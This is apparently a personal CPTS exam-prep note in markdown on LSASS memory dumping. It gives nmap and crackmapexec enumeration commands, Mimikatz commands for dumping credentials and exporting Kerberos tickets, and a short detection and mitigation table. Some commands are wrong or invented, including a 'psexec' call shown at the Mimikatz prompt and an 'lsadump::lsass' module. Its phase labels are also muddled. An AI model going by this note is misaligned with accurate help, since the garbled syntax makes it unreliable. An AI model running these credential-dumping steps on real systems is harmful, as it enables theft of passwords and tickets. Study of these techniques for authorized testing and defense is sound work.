```markdown
---
tags:
  - cpts
  - penetration-testing
  - "LSASS Memory Dumping"
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# LSASS Memory Dumping

> **🎯 Objective:** Understand and execute the process of dumping LSASS memory to extract plaintext credentials.

---

## 📋 Overview

LSASS (Local Security Authority Subsystem Service) is a critical Windows service that handles security-related tasks such as authentication, authorization, and session management. The objective here is to dump the memory of this service to retrieve sensitive information like plaintext passwords, Kerberos tickets, and other secrets.

**Key Concepts:**
- LSASS
- Memory Dumping
- Mimikatz

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sS -p 445 <TARGET_IP>
```

### Service-Specific Enumeration
```bash
crackmapexec smb <TARGET_IP> -u 'user' -p 'password'
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `lsass.dmp` / `lsass.mem` | Memory dump of LSASS service |

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Weak SMB credentials | Compromise of sensitive data | High |
| Insecure memory permissions | Unauthorized access to LSASS | Critical |

### Misconfiguration Checklist
- [ ] Weak or default SMB service configurations
- [ ] Insufficient memory protection settings

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Memory Dumping with Mimikatz
```bash
mimikatz # privilege::debug
mimikatz # token::elevate
mimikatz # lsadump::lsass
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
mimikatz # sekurlsa::tickets /export
```

### Persistence & Lateral Movement
```bash
mimikatz # psexec <TARGET_IP> -u 'user' -p 'password'
```

---

## 🗺️ Exam Mental Model

```text
LSASS Memory Dumping -> Initial Reconnaissance (nmap) -> Service-Specific Enumeration (crackmapexec) -> Exploitation (Mimikatz) -> Post-Exploitation (Privilege Escalation, Lateral Movement)
```

> [!SUCCESS] LSASS Memory Dumping Rule of Thumb
> Always ensure you have the necessary permissions before attempting to dump LSASS memory.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Weak SMB credentials | Monitor for unauthorized access attempts | Implement strong password policies and multi-factor authentication |
| Insecure memory permissions | Use tools like Sysmon to monitor process creation events | Harden LSASS service configurations |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. LSASS is a critical Windows service that manages security-related tasks.
> 2. Memory dumping of LSASS can reveal sensitive information such as plaintext passwords and Kerberos tickets.
> 3. Use Mimikatz for memory dumping but ensure you have proper authorization.

---

## 🔗 Related Topics

- [[Privilege Escalation]]
- [[SMB Enumeration]]
- [[Memory Forensics]]

---

## 🧪 Practice

- [ ] HTB Room: LSASS
- [ ] CTF Challenge: Memory Dumping
```

```bash
nano /home/icarus/Documents/CPTS-PREP-NOTES/lsass-memory-dumping.md
```